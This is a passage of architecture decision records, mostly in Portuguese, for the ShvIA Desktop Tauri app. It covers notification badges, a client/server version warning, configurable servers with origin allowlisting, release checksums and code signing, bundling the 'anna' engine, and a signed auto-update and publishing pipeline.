  do WebView (inclusive o dedupe `shvia_pt_notified` dos alertas de preço, que
  pode disparar uma notificação-resumo no primeiro acesso). O binário antigo
  instalado continua abrindo o host legado: é por isso que o legado **precisa**
  seguir no ar até a frota atualizar. No mobile a atualização passa por **review
  da Apple**, então o build novo tem de ser submetido ANTES de qualquer redirect
  do host antigo, não depois. Cobertura: `cargo test` (allowlist, incluindo ápex
  e sufixo-armadilha `ai.shvia.org.evil.com`) e `npm run build`.

## ADR-017 — Notificação: badge no ícone entra, clique→navegar não é possível com o plugin

- **Data:** 27/07/2026 · **Status:** Aceito · **Revisa:** [ADR-011](#adr-011--notificações-nativas-dos-alertas-de-preço-ponte-via-canal-do-modo-code)
- **Contexto:** o ADR-011 entregou notificação nativa e registrou como limite "v1 sem
  clique→abrir `/precos`; o badge navega", deixando o clique como coisa a fazer
  depois. Ao ir implementar (item **D8** do
  [comparativo 9router × hermes](https://github.com/samirhvbr/shvia-web/blob/master/docs/comparativos/9router-hermes.md)),
  a leitura do `tauri-plugin-notification` **2.3.3** mostrou que não é questão de
  esforço: o `desktop.rs` expõe só `title`, `body`, `icon`, `sound` e `show`. Não há
  callback de clique nem ação. O `register_action_types` e o handler de ação existem
  **apenas no `mobile.rs`**.
- **Em paralelo,** o servidor mudou: o ShvIA 2.60–2.63 passou a produzir notificação
  para resultado de **rotina**, fim de **lote** e aviso de **destino de entrega
  morto**, todos pelo mesmo `DeliveryRouter`, e expôs `GET /api/v1/notifications`. O
  shim daqui pollava `/api/v1/price-alerts?unread=1` — conhecia **um** tipo de evento
  e não veria nenhum dos novos.
- **Decisão:**
  1. **Poll na rota genérica** `/api/v1/notifications?unread=1`. O desktop passa a
     acompanhar o servidor sem precisar de um poll novo por feature. Título e corpo
     vêm **achatados** do servidor, então a casca não conhece a estrutura do Laravel.
  2. **Badge no ícone** via `WebviewWindow::set_badge_count`, nova ação `badge` na
     ponte (fire-and-forget, como o `notify`). Postado em **todo** poll, não só
     quando há novidade — é o que faz a contagem **zerar** quando o usuário lê no
     painel.
  3. **Clique→navegar fica FORA**, e não como dívida: é limitação do plugin no
     desktop. Se algum dia importar de verdade, o caminho é trocar de plugin ou
     chamar a API do SO direto — decisão de outra ordem, não um "to-do".
- **Consequências / limites:**
  - **Windows não tem badge.** `set_badge_count` é `Unsupported` lá; o caminho é
    `set_overlay_icon`, que pede uma **imagem** com o número desenhado, não um
    inteiro. Ficou de fora conscientemente: renderizar dígito em `Image` a cada
    mudança de contagem é trabalho de outra ordem para retorno pequeno.
  - Sem clique, **o badge é o único sinal persistente** depois que o toast do SO
    desaparece. É por isso que ele deixou de ser enfeite e passou a ser a peça
    central do item.
  - Erro de `set_badge_count` é **silencioso**: ambiente sem suporte (Windows, alguns
    WMs de Linux) não é motivo para poluir o log a cada 60 s.
  - No **macOS**, notificação continua exigindo app empacotado/assinado — em
    `tauri dev` pode não aparecer (limite herdado do ADR-011).
  - **Validação:** `cargo clippy -D warnings` passa. O **teste ao vivo é na máquina do
    Samir**: com uma rotina do ShvIA entregando em `inapp`, a notificação e a
    contagem no dock têm de aparecer com a janela em segundo plano.

## ADR-018 — Gate de versão cliente↔servidor: avisa, nunca bloqueia

- **Data:** 27/07/2026 · **Status:** Aceito
- **Contexto:** o modal Sobre já lia `version.app` do `GET /api/v1/health` para
  mostrar a versão do ShvIA, mas o uso era **puramente informativo** — não havia como
  o servidor dizer "essa casca é velha demais para o que eu mudei". Item **D6** do
  [comparativo 9router × hermes](https://github.com/samirhvbr/shvia-web/blob/master/docs/comparativos/9router-hermes.md),
  e pré-requisito honesto do **D1** (auto-update): não se força atualização sem antes
  saber avisar.
- **Decisão:** o **servidor** declara o que espera, em
  `version.clients.desktop` do `/api/v1/health` (ShvIA 2.64.0):
  `min_version`, `latest_version`, `changelog_url`, `notice`. O cliente compara com o
  build do pacote e:
  - **abaixo do `min_version`** → tarja dispensável no rodapé, com o motivo e o link
    do changelog;
  - **abaixo do `latest_version`** → **nada na tela**. "Existe uma versão nova" não é
    problema, e virar tarja para isso é o caminho mais curto para o usuário aprender
    a ignorar tarjas.
- **AVISA, nunca bloqueia — e isso é decisão, não preguiça:** esta casca é **fina**,
  a UI é o Blade do próprio servidor. Na quase totalidade dos casos o cliente velho
  **funciona**, só perde uma ponte nativa nova. Bloquear transformaria um
  `min_version` digitado errado no servidor numa **interrupção total** de todo mundo.
  Quebra real de contrato se resolve na **rota específica** devolvendo erro, não num
  gate genérico de versão.
- **Detalhes que evitam gate irritante:**
  - **Dispensar é lembrado por versão DO SERVIDOR** (`shvia_vg_dismissed`), não por
    booleano. Se o servidor subir de novo pedindo outra coisa, o aviso volta — com um
    booleano, o usuário dispensaria uma vez e nunca mais seria avisado.
  - **Comparação numérica campo a campo.** Como string, `0.9.2 > 0.13.0` — é o erro
    clássico de comparar versão.
  - **Fail-open em cada passo:** sem canal nativo, sem rede, JSON inesperado, versão
    não-parseável → **no-op**. Gate que se engana e atrapalha é pior que gate nenhum,
    porque o custo cai em cima de quem está tentando trabalhar. O `min_version`
    default no servidor é `0.0.0`, então um deploy que esqueça de configurar não
    avisa nada.
  - O link do changelog é `https` externo, então o `on_navigation` já o manda para o
    **navegador do SO** — o usuário não perde a sessão do ShvIA.
- **Consequências / limites:** o gate roda só em **página remota** (`is_server_host`),
  como as outras pontes; da casca local não há sessão nem CORS. Não há
  auto-atualização — isso é o **D1**, e este ADR é o pré-requisito dele.
  **Validação:** `cargo clippy -D warnings` passa. O **teste ao vivo é na máquina do
  Samir**: subir `CLIENT_DESKTOP_MIN_VERSION=0.99.0` no servidor deve fazer a tarja
  aparecer; dispensar e recarregar não deve trazê-la de volta; bumpar a versão do
  servidor deve trazer.

## ADR-019 — Servidor configurável, probe no Rust e o CSP que destravou

- **Data:** 27/07/2026 · **Status:** Aceito
- **Contexto:** o endereço do ShvIA era a constante `SHVIA_URL` em `src/main.ts`.
  Item **D4** do [comparativo 9router × hermes](https://github.com/samirhvbr/shvia-web/blob/master/docs/comparativos/9router-hermes.md),
  e o item (a) que faltava da F2. Sem ele não há **on-prem** (cliente com o próprio
  ShvIA) nem apontar a casca para um servidor local em desenvolvimento.
- **O bloqueio não era de UI, era de CSP.** O `csp` do `tauri.conf.json` é
  **estático**, e o `connect-src` listava os FQDNs porque a casca fazia
  `fetch(.../api/v1/health)`. Um `connect-src` estático **não pode** listar uma URL
  que o usuário acabou de digitar. Enquanto o probe fosse JavaScript, servidor
  configurável era impossível — não por decisão, por CSP.
- **Decisão:** o probe **sai do JavaScript** e vira `TcpStream::connect_timeout` no
  Rust (`server::probe`, exposto como `shvia_server_probe`). Com isso o
  `connect-src` perdeu os três FQDNs e a casca lê o endereço de
  `shvia_server_config`, que resolve o `server.json` do diretório de config do app e
  cai no embutido quando não há nada.
- **Ganho de lado:** o timeout caiu de **15 s para 4 s**. Os 15 s do
  [ADR-012](#adr-012--timeout-do-ping-de-alcance-o-cold-start-do-webkitgtk-custa-5-6-s) existiam só para absorver o cold-start do WebKit — 5-6 s antes
  de qualquer resposta no primeiro request da engine "fria". O `connect` do Rust
  responde em dezenas de milissegundos, então o número que existia para esconder o
  problema saiu junto com o problema.
- **O host configurado passa a ser INTERNO** — a decisão mais pesada aqui. Ele
  recebe as **pontes nativas**: Modo Code (spawn de processo local, leitura de FS),
  notificação, badge, gate de versão, token de capacidade. Não existe meio termo
  útil: casca que abre o servidor do cliente **sem** as pontes entrega um navegador,
  não o ShvIA Desktop. O que torna isso aceitável, e o que precisa continuar
  valendo:
  - a URL só entra por uma tela **nativa da casca local**, digitada por quem está no
    teclado. **Página remota não alcança os comandos:** a capability `default` não
    declara `remote`, então o ACL do Tauri recusa `invoke` de origem remota — sem
    isso, um servidor comprometido se auto-configuraria como destino permanente do
    app. É o [ADR-001](#adr-001--base--shvterm-tauri-2-fork-claude-descartado) continuando a valer, agora com um `invoke_handler`
    no meio;
  - **`https` obrigatório** fora de loopback. `http` em rede entregaria a sessão em
    claro — e aqui rebaixa o perímetro inteiro, não só o transporte;
  - credencial embutida (`https://user:senha@host`) é **recusada**, não descartada
    em silêncio: descarte calado deixaria a pessoa achando que está autenticada;
  - a tela **diz em português** que o servidor recebe acesso nativo, antes de salvar.
- **Alcance não é identidade, e isso é escopo declarado.** O probe abre um TCP e
  fecha: responde "tem alguém escutando", exatamente como o `no-cors` respondia
  (resposta opaca não deixava ler nada). Não valida certificado nem confere que é um
  ShvIA. Falar HTTPS do Rust exigiria `reqwest` + rustls, e o binário ainda não paga
  esse custo — o **D1** (auto-update) trará um cliente HTTP de verdade e a validação
  de identidade entra com ele. Até lá o feedback é a própria página: URL errada abre
  um site errado, e isso é visível na hora.
- **Sem assistente de primeiro uso.** A linha "Servidor: host — trocar" fica visível
  no splash e na tela offline, e é o ponto de entrada. Um wizard bloqueante puniria
  os 99% que usam o padrão para servir os 1% de on-prem; a linha também responde
  "para onde este app vai entrar?", que é informação útil sempre.
- **Fail-open na leitura:** `server.json` ausente, com JSON corrompido ou com URL que
  não passa na validação de **hoje** cai no embutido. Um arquivo editado à mão com
  lixo dentro não pode virar tela branca. A revalidação na leitura também significa
  que endurecer a regra desqualifica o que uma versão antiga gravou.
- **Consequências / validação:** `cargo test` 21/21 (9 de `server::normalize`/`probe`
  e o que trava o perímetro: host configurado entra, a vizinhança dele não, e `http`
  continua fora mesmo sendo o host configurado), `cargo clippy -D warnings` e `tsc`
  limpos. Entrou `@tauri-apps/api` no `package.json` — a casca não tinha como falar
  com o Rust (`withGlobalTauri: false` e nenhum comando existia até aqui).
  **Teste ao vivo na máquina do Samir:** `?server` abre o formulário; salvar um host
  inalcançável deve cair em offline com auto-retry; "Voltar ao padrão" deve reaparecer
  só quando não é o embutido; e o Modo Code deve continuar funcionando no host padrão.

### 2026-11-12 amendment — trust the complete origin

The native bridge trusts scheme, host and effective port together through `is_server_origin`.
Built-in aliases are HTTPS origins on port 443. A configured server adds only its saved origin,
including a non-default port or an HTTP loopback development server; saving a replacement removes
that previous configured origin. User information in URLs is rejected. The local packaged shell
and debug Vite shell remain navigation-only origins, with their own exact ports.

Navigation, bridge injection, Windows IPC, account resumption, microphone permission and credential
endpoint checks share this policy. Credential endpoints and microphone permission continue to require
HTTPS. Injected scripts also compare `location.origin` with the approved origin when they execute,
so a navigation between the load event and evaluation does not transfer capabilities.

## ADR-020 — Checksums e `release.json` saem do build LOCAL; assinatura no Windows

- **Data:** 27/07/2026 · **Status:** Aceito
- **Contexto:** item **D9** do
  [comparativo 9router × hermes](https://github.com/samirhvbr/shvia-web/blob/master/docs/comparativos/9router-hermes.md),
  e **insumo do D1** (auto-update): sem manifesto, o updater não tem o que ler. O
  estado até aqui: o macOS assinava e notarizava no `build-local.sh`, mas havia
  **zero checksum em qualquer plataforma** e o `build-local.ps1` não tinha **uma
  linha** de assinatura.
- **A restrição que define tudo:** a **matriz de CI de release foi removida na 0.4.6**
  por custo e segue local por decisão (02/09/2026: mesmo com a conta em GitHub
  Enterprise, runners macOS custam 10x nos minutos — ver `docs/build.md`). Então cada
  SO é empacotado numa **máquina diferente**, e nenhuma vê os artefatos das outras. O
  hermes gera o manifesto num `scripts/release.py` de CI; aqui isso não existe para
  copiar.
- **Decisão:** `scripts/release-manifest.mjs` (Node puro, uma implementação para os
  três SOs — mesmo padrão do `git-sync.mjs` e do `sync-version.mjs`), chamado no fim
  dos dois scripts de build. Ele produz:
  - um **`.sha256` ao lado de cada instalador**, no formato que `sha256sum -c` e
    `shasum -a 256 -c` leem direto. Quem baixa não precisa saber que existe um
    manifesto para verificar um arquivo;
  - o **`release.json`** na raiz: versão, data e, por plataforma, nome/tamanho/hash
    de cada artefato.
- **O manifesto MESCLA, não sobrescreve.** É a consequência direta de um build por
  máquina: sobrescrever faria o build do Windows **apagar a entrada do macOS**, e o
  D1 leria um manifesto que promete uma plataforma só. Cada build atualiza apenas a
  sua e preserva as outras, e o script **diz quais faltam** — sem esse aviso,
  publicar uma release com uma plataforma só é erro silencioso.
- **Versão diferente descarta o manifesto inteiro.** Misturar artefatos de versões
  no mesmo `release.json` é pior que recomeçar: o updater baixaria 0.15.0 no macOS e
  0.14.0 no Windows achando que são a mesma release. Pelo mesmo motivo o script
  **ignora artefato que não é da versão atual** — pego rodando, um
  `ShvIA_0.8.2.dmg` esquecido no bundle dir entrou no manifesto da 0.15.0.
- **O hash vem DEPOIS de assinar.** Assinatura e `stapler` **alteram os bytes**; um
  sha256 calculado antes descreveria um arquivo que não existe mais, e o updater
  recusaria o download por hash divergente. Nos dois scripts o manifesto é o último
  passo.
- **Assinatura no Windows:** `signtool` sobre o `.msi` **e** o `-setup.exe` — são
  dois instaladores distintos, e assinar só um deixa metade dos usuários vendo
  "Editor desconhecido" no SmartScreen (o equivalente Windows do "app danificado"
  que o macOS mostra sem Developer ID; ele esconde o botão de instalar atrás de
  "Mais informações", e a maioria desiste ali).
  - `/tr` (timestamp RFC3161) **não é opcional**: sem ele a assinatura expira junto
    com o certificado, e um instalador de hoje deixa de ser confiável no dia em que
    o cert vencer.
  - `signtool verify /pa` roda sempre depois: assinar sem conferir deixa passar cert
    expirado ou cadeia incompleta, que o usuário descobre no SmartScreen.
  - **Credencial nunca no repo**, e a preferência é
    `SHVIA_WIN_CERT_THUMBPRINT` (cert no repositório do Windows, chave privada não
    vira arquivo) sobre `SHVIA_WIN_PFX` + senha em env de sessão.
  - **Sem certificado o build segue e AVISA em amarelo.** Mesma postura do macOS —
    mas com aviso explícito, porque build sem assinatura que parece normal é o que
    faz alguém publicar e descobrir pelo relato do usuário.
- **`release.json` é gitignorado.** É artefato de build, não fonte: cada máquina
  regenera para a sua plataforma e o conteúdo depende de binários não versionados.
  Versionar traria conflito em todo build e um hash no git que não corresponde a nada.
- **Consequências / validação:** `bash -n build-local.sh` e `node --check` passam, e
  o manifesto foi exercitado com artefato de mentira (mesclagem, hash, filtro de
  versão e o aviso de plataforma faltando). **NÃO validado:** o `build-local.ps1`
  (não há PowerShell nesta máquina) e a assinatura de verdade (não há certificado).
  **O teste real é na máquina Windows do Samir**, e ele deve rodar `-NoSign` uma vez
  antes para ver o aviso amarelo.
- **De passagem:** os dois scripts diziam "replicando o que
  `.github/workflows/build.yml` faz nos runners". Esse arquivo **não existe desde a
  0.4.6** — a referência morta saiu.
- **Adendo 0.17.0 (item D1):** o `release-manifest.mjs` passou a carregar também a
  **assinatura minisign** — o `<artefato>.sig` que o Tauri grava quando
  `TAURI_SIGNING_PRIVATE_KEY` está no ambiente. É o campo que o
  `tauri-plugin-updater` exige; sem ele o plugin **recusa** o update, e o endpoint do
  ShvIA (v2.74.0) trata o artefato como inexistente — melhor que o app baixar 80 MB
  para depois rejeitar. O script **avisa quando NADA foi assinado**, porque o sintoma
  sem esse aviso seria "o auto-update nunca oferece nada": silencioso e difícil de
  rastrear até aqui.

  **O plugin ainda NÃO está ligado, e é decisão.** Ele exige o par minisign, que só o
  operador gera:

  ```bash
  npx tauri signer generate -w ~/.shvia/updater.key   # UMA vez, FORA do repo
  ```

  A **pública** vai em `tauri.conf.json` (`plugins.updater.pubkey`) e **é
  versionada** — chave pública é para ser pública. A **privada** fica fora da árvore e
  entra no ambiente do build.

  Ligar o plugin com uma pubkey placeholder seria **pior que não ligar**: ou falha em
  silêncio e ninguém descobre até precisar de um update urgente, ou alguém esquece de
  trocar e a verificação de assinatura vira teatro. O lado do servidor já está pronto
  e documentado em
  `SHVIA-WEB/docs/INFRA/AUTO-UPDATE-DESKTOP.md`.

## ADR-021 — O `anna` viaja no instalador (`externalBin`), e o empacotado vence o do PATH

- **Data:** 27/07/2026 · **Status:** Aceito
- **Contexto:** item **D5**. O Modo Code é a feature mais cara de construir do
  produto, e o `anna` era **pré-requisito externo**: quem instalava o ShvIA Desktop
  **não tinha Modo Code** até rodar um `install.sh` de outro repo (ou pôr um `.exe`
  no PATH, no Windows). É o gargalo de adoção — a funcionalidade existe e a maioria
  nunca chega nela.
- **Decisão:** o `anna` vai no bundle como **`externalBin`** (sidecar do Tauri),
  preparado por `scripts/stage-anna.mjs` antes do `tauri build`.
- **`externalBin` e não `resources`, por dois motivos concretos:**
  1. o `externalBin` põe o binário **ao lado do executável do app**
     (`Contents/MacOS/` no macOS), que é exatamente o **primeiro** lugar onde o
     `resolve_bin()` já procurava. Com `resources` ele iria para
     `Contents/Resources/` e o lookup existente não o acharia;
  2. ele entra na **assinatura do bundle**. Isso não é conforto: um executável **não
     assinado** dentro de um `.app` assinado **reprova na notarização** da Apple — e
     o sintoma seria o **app inteiro** sendo recusado, não o `anna`.

  O preço é o nome com **target triple** (`anna-aarch64-apple-darwin`), que é
  justamente o que o script resolve.
- **O empacotado VENCE o do PATH.** Ele é o que foi testado com **esta** versão do
  app. Um `anna` velho esquecido no PATH — o caso comum de quem instalou à mão meses
  atrás — passaria a decidir o comportamento do Modo Code, e o sintoma seria
  "funciona na sua máquina" sem ninguém suspeitar do PATH. A ordem do `resolve_bin()`
  já era essa; o que mudou é que agora **existe** um empacotado, então a ordem passou
  a ter consequência e virou decisão documentada.
- **Ausência não derruba o build.** Sem `anna` no PATH (ou com `--no-anna`), o app
  sai sem o motor e o `resolve_bin()` continua procurando no PATH em runtime — o
  comportamento de antes deste item. Derrubar o build aqui transformaria "não
  consegui melhorar a adoção" em "não consegui empacotar o app".
- **Mas binário que não responde `--version` é ERRO.** Provavelmente é de outra
  arquitetura ou está corrompido; empacotar assim entregaria um Modo Code quebrado
  **por dentro de um app que parece completo** — pior que não empacotar.
- **A versão empacotada SEMPRE aparece no log do build.** Empacotar "o que estiver
  instalado" é como uma versão velha vai parar dentro de um release; o número tem de
  estar no log para alguém poder conferir depois.
- **Handshake de prontidão** (`engineStatus` na ponte): devolve `found`, `bundled`,
  `version` e `path`. `found` e `version` são campos **separados** de propósito —
  `found: true` com `version: null` é "está lá e não roda", diagnóstico diferente de
  "não está lá", e sem essa distinção o usuário fica reinstalando o que já está
  instalado. É também o insumo do **D7** (doctor).
- **`src-tauri/binaries/` é gitignorado:** artefato de 8 MB, e a versão certa depende
  de qual `anna` a máquina de build tem.
- **Consequências / validação:** `cargo clippy -D warnings`, `cargo test` 21/21,
  `bash -n`, `node --check`, e o `stage-anna.mjs` exercitado de verdade (empacotou o
  `anna 0.8.5` desta máquina). **NÃO validado:** o bundle final com o sidecar dentro
  (exige `npx tauri build`, que é pesado) e o `build-local.ps1`. **O teste real é
  instalar o `.dmg` numa máquina SEM `anna` e abrir o Modo Code.**

### Update (30/11/2026, 1.45.4): a published build carries anna

"Ausência não derruba o build" still holds for a build that is not published, and no longer holds for a published one.
The Mac 1.45.0 was published without anna: the build Mac had none, `stage-anna.mjs` warned and exited 0, and nothing
between that warning and the upload looked again. A Mac that updated to it had the SHVIA engine only through an `anna`
of its own on PATH. Shipping without the engine is now a choice someone makes, never what happens when a machine lacks it:
`build-local.sh --publish` passes `--exigir-ultima`, and with it a missing anna stops the staging, a bundle without one
is not reused, and a Mac publish checks that the app going up has `Contents/MacOS/anna`. `--no-anna` is the one way
to publish without it. A local build keeps the behavior above, so a machine with no anna can still build the app to
test it. Details in [build.md](build.md#what-is-packaged-and-what-must-exist-at-runtime).

## ADR-022 — Auto-update ligado: o par minisign existe, e o updater é dirigido pelo Rust

- **Data:** 2026-07-28 · **Status:** aceito · **Versão:** 1.0.0 · **Item:** D1
- **Contexto:** o servidor já servia o manifesto desde a v2.74.0 do ShvIA e o
  `release-manifest.mjs` já capturava o `.sig` desde a 0.17.0 (ADR-020). Faltava **uma
  ação de operador**: gerar o par minisign. O Samir gerou em 28/07/2026 na máquina que
  também tem o material da Apple, e a pública entrou no `tauri.conf.json`.

### O que foi decidido

- **A chave privada vive em UMA máquina** (a de release, que é a que tem o certificado
  da Apple) **+ o cofre**. Não é espalhada pelas máquinas de desenvolvimento. O
  `.pub` é versionado — chave pública é para ser pública.
- **Nenhuma capability para a página remota.** A capability `default` **não** declara
  `updater:default`. O plugin é dirigido só pela API Rust, como `dialog` e
  `notification` já eram. Updater é o pior candidato possível a exceção do ADR-001:
  um servidor comprometido que alcança `install` **escolhe qual binário roda na
  máquina do usuário** — deixa de ser XSS e passa a ser execução de código nativo.
- **O endpoint é remontado em runtime a partir do servidor CONFIGURADO.** O
  `plugins.updater.endpoints` do `tauri.conf.json` é estático, e desde o D4 (ADR-019)
  o servidor é configurável. Endpoint fixo faria uma instalação **on-prem** consultar
  o `ai.shvia.org` e instalar o build de outra infraestrutura — o mesmo tipo de furo
  de perímetro que o `is_server_host` fecha na navegação. O valor do
  `tauri.conf.json` vale só como default.
- **`createUpdaterArtifacts: true` no bundle.** Sem isso o Tauri **não gera** o
  `.app.tar.gz` / `.AppImage.tar.gz` nem os `.sig` — e o sintoma seria o
  `release-manifest.mjs` avisando "nada assinado" para sempre, com a chave já no
  lugar. É a peça que faz a assinatura existir, não só ser lida.
- **AVISA e pergunta; não instala sozinho.** Uma pergunta só, com o reinício dito na
  própria pergunta. Update silencioso que reinicia o app no meio de uma conversa com
  a Anna é pior que o problema que resolve. E **uma** pergunta e não duas
  ("baixar?" → "reiniciar?") porque no Windows o instalador toma a mão do processo:
  a segunda pergunta seria uma promessa que não se pode cumprir.
- **"Depois" é gravado por VERSÃO** (`updater.json`), não como booleano. Booleano
  faria um "Depois" clicado uma vez desligar o updater para sempre — a falha
  silenciosa que este item existe para não ter. Mesmo raciocínio do "dispensar por
  versão de servidor" do gate de compatibilidade (ADR-018).
- **Guarda de reentrância** (`EM_ANDAMENTO`): o timer de 6 h e o clique no menu são
  independentes e podem coincidir. Sem a guarda, dois downloads de ~80 MB e duas
  chamadas concorrentes de `install` sobre o mesmo bundle.
- **Checagem automática é silenciosa; a manual sempre responde.** Quem não pediu para
  checar não recebe diálogo de erro por falha de rede. Mas menu que não dá sinal
  nenhum parece quebrado, então a manual responde até "você já está na mais recente".
- **Thread própria, não `async_runtime::spawn`.** O ciclo bloqueia em diálogo nativo
  por tempo indeterminado (esperando o usuário); num worker do runtime compartilhado
  isso prenderia um slot do resto do app.

### Consequências

- **Esta é a última instalação manual.** Quem está na 0.18.0 ou anterior **não tem
  updater** e precisa instalar a 1.0.0 à mão; da 1.0.0 em diante o app se mantém.
  É o que faz os itens seguintes da trilha desktop (D2, D3, D7) chegarem aos usuários
  sem reinstalação em cada máquina — e é o motivo do bump para **1.0.0**.
- **Perder a chave privada é irreversível na prática:** a pubkey fica compilada no
  binário, então todo install existente recusa update assinado por chave nova. O
  caminho de recuperação é reinstalação manual em cada máquina.
- **Validação:** `cargo clippy` limpo, `cargo test` 22/22 (+1: o formato do path do
  endpoint, que se errado devolveria 404 em vez do manifesto).
- **✅ Ciclo de ponta a ponta VALIDADO em 28/07/2026 (1.0.0 → 1.0.1).** A 1.0.1 foi
  publicada em `ai.shvia.org` e a 1.0.0 instalada neste Mac achou, baixou, instalou e
  reiniciou pelo menu **Ajuda → Verificar atualizações…**; depois do reinício o modal
  Sobre mostra `v1.0.1` e a mesma checagem responde "você já está na versão mais
  recente". A **1.0.1 não tem mudança de código** — é um bump puro, feito só para
  exercitar o updater, e está registrada como tal.
- **🐛 O que o teste real pegou, e nenhum teste automatizado pegaria:** o
  `.app.tar.gz` **não subiu** para o servidor na primeira tentativa. O artefato do
  updater fica em `bundle/macos/` e o `.dmg` em `bundle/dmg/` — um upload de um
  diretório só perde exatamente o único arquivo que o updater baixa. E o sintoma
  engana: o endpoint devolve **200 com `signature` e `url` preenchidos**, porque o
  manifesto está correto; a falha só aparece quando o app tenta baixar. Por isso o
  passo de publicação virou checklist com verificação de `sha256` **pela URL
  pública** em `SHVIA-WEB/docs/INFRA/AUTO-UPDATE-DESKTOP.md` §4 — vai acontecer de
  novo na máquina Windows.

## ADR-023 — Publicar é passo do build (`--publish`), e o manifesto mescla pelo servidor

- **Data:** 2026-07-28 · **Status:** aceito · **Versão:** 1.0.2 · **Item:** D1
- **Contexto:** a 1.0.1 validou o auto-update, mas o passo de publicação era `scp` à
  mão — e na primeira tentativa o `.app.tar.gz` **ficou de fora**. O endpoint
  continuou devolvendo `200` com `signature` e `url` preenchidos (o manifesto estava
  correto), então nada acusou o problema até o app tentar baixar.

### O que foi decidido

- **A lista de arquivos sai do `release.json`, não de um glob de diretório.** É a
  correção direta da causa: no macOS o artefato do updater está em `bundle/macos/` e o
  instalador humano em `bundle/dmg/`; no Linux, `.AppImage.tar.gz` e `.AppImage` no
  mesmo diretório mas com papéis diferentes. Qualquer lista escrita à mão erra em
  algum SO. Derivando do manifesto, **o que sobe é por construção o que o manifesto
  declara** — e artefato declarado que não existe no disco **aborta** a publicação,
  porque publicar manifesto apontando para arquivo ausente é exatamente o 404 que só
  aparece no download.
- **O manifesto publicado é baixado ANTES de gerar o novo.** O merge de plataformas
  passa a acontecer sozinho, contra o que está no ar. Isso **substitui** o passo
  manual de "copiar o `release.json` de uma máquina para a próxima antes de buildar
  lá", que era frágil pela pior razão possível: esquecê-lo não quebra nada visível —
  publicar do macOS apagaria a entrada do Windows e só os usuários de Windows
  parariam de receber update, sem sintoma no build nem no endpoint.
- **Verificação pela URL pública, não pelo diretório do servidor.** Baixa o artefato
  assinado e compara o `sha256` com o do manifesto. Conferir no diretório provaria
  só que o arquivo existe; pela URL prova que o Apache o serve **e** que chegou
  inteiro. Upload truncado dá `200` com bytes errados, e o sintoma seria falha de
  assinatura no cliente — mensagem que não aponta para o upload.
- **A senha do scp nunca entra em variável nem em arquivo.** Um `scp` só com todos os
  arquivos (uma conexão, um prompt), e `ssh-copy-id` documentado para quem quiser
  eliminar o prompt. Guardar senha de root em env de build seria trocar um
  inconveniente de 5 segundos por um segredo em texto claro na máquina de release —
  a mesma que guarda a chave do updater.
- **Destino e base pública são constantes documentadas** (`SHVIA_PUBLISH_DEST`,
  `SHVIA_PUBLIC_BASE`), sobrescrevíveis por flag. Não são segredo: o destino é host
  da tailnet e a base é a URL que o app já usa. On-prem sobrescreve as duas.

### ⚠️ CORRIGIDO na 1.1.1 — este diagnóstico estava ERRADO (ver ADR-025)

> O texto abaixo ficou aqui porque a conclusão errada é a parte instrutiva: o
> **sintoma** (Linux em 204) era real, a **causa** que eu apontei não era.
>
> Eu escrevi que o `EXTENSOES.linux` do `release-manifest.mjs` precisava de
> `.AppImage.tar.gz` e que sem ele o artefato de updater do Linux não entrava no
> manifesto. **O `.AppImage.tar.gz` não existe.** Ele é o formato LEGADO
> (`createUpdaterArtifacts: "v1Compatible"`); com `true`, o Tauri 2 assina os bundles
> **direto**, e um build real de Linux (1.1.0, 28/07) produziu `.deb.sig`, `.rpm.sig`
> e `.AppImage.sig` — nenhum tarball. O manifesto do Linux sempre esteve **correto**,
> com os três artefatos assinados.
>
> A causa real era do **lado do servidor**: o `artefatoPara` do ShvIA procurava
> `.AppImage.tar.gz`. Corrigido na v2.86.6 do SHVIA-WEB. A entrada
> `.AppImage.tar.gz` que adicionei ao `EXTENSOES.linux` ficou — é inofensiva e serve
> se algum dia o bundle voltar a `v1Compatible` — mas **não** era o que faltava.
>
> **De onde veio o erro:** li o docblock do `install_appimage` do plugin, que desenha
> a estrutura `[App].AppImage.tar.gz → [App].AppImage`, e tratei o desenho legado
> como requisito. O código logo abaixo desmente: `if infer::archive::is_gz(bytes)`
> extrai, **senão grava os bytes direto** — o plugin aceita as duas formas. Doc de
> dependência descreve o que já existiu, não o que o build gera hoje; o que decide é
> a saída do build, e ela estava disponível.

### Consequências

- **Validação:** `bash -n`, `node --check`, `--help` conferido, e os três trechos
  `node -e` do publish exercitados contra o `release.json` real da 1.0.1 — a lista
  montada acha os dois artefatos nos **dois diretórios diferentes** (que é o bug que
  o item existe para impedir), e a verificação de `sha256` pela URL pública passa
  contra o que está publicado agora.
- **NÃO validado:** o `scp` em si (exigiria republicar) e o caminho do Linux (não há
  build de Linux nesta máquina). **O `build-local.ps1` continua sem `--publish`** —
  publicação no Windows segue manual, e está avisado em `docs/build.md`.

## ADR-024 — Reusar build da mesma versão, e exigir a chave do updater ANTES de compilar

- **Data:** 2026-07-28 · **Status:** aceito · **Versão:** 1.0.3 · **Item:** D1
- **Contexto:** dois atritos reais no mesmo dia. (a) Esquecer o `--publish` custava
  um rebuild inteiro só para subir arquivo que já existia no disco. (b) Na máquina
  **Linux**, o build compilou por **2m01s**, gerou `.deb`/`.rpm`/`.AppImage` e então
  abortou com `A public key has been found, but no private key` — porque
  `createUpdaterArtifacts: true` (ADR-022) faz o Tauri **exigir**
  `TAURI_SIGNING_PRIVATE_KEY`, e ele só verifica isso no fim do empacotamento.

### Reuso de build — e por que "o arquivo existe" não serve como teste

O macOS mostra o problema: o artefato do updater é `ShvIA.app.tar.gz`, **sem versão
no nome**. Presença não distingue o build de agora de sobra de um build anterior. A
identidade vem do `sha256` que o `release.json` gravou, então o teste é:

1. `release.json` existe e é da versão de `version.md`;
2. todo artefato declarado para esta plataforma existe no disco;
3. o `sha256` de cada um **ainda confere** — é isto que dá identidade ao arquivo sem
   versão no nome;
4. **nenhuma fonte é mais nova que o artefato mais antigo.**

**O passo 4 é o que torna o atalho seguro, e sem ele o atalho seria uma armadilha:**
editar código sem bumpar a versão passa em 1–3 — o `release.json` antigo continua
descrevendo os binários antigos *corretamente* — e publicaríamos **binário velho,
assinado, como se fosse a versão nova**. Falha silenciosa e com selo de autenticidade,
que é pior que erro. Fontes observadas: `src/`, `src-tauri/src/`,
`src-tauri/capabilities/`, `src-tauri/binaries/` (o `anna` do D5 não aparece em
nenhuma outra), `index.html`, os manifests e `tauri.conf.json`.

`scripts/` **não** entra de propósito: mudar o gerador de manifesto não invalida os
binários, e o manifesto é regenerado em toda execução de qualquer forma.

Incluir os manifests só é seguro porque o `sync-version.mjs` **escreve apenas quando
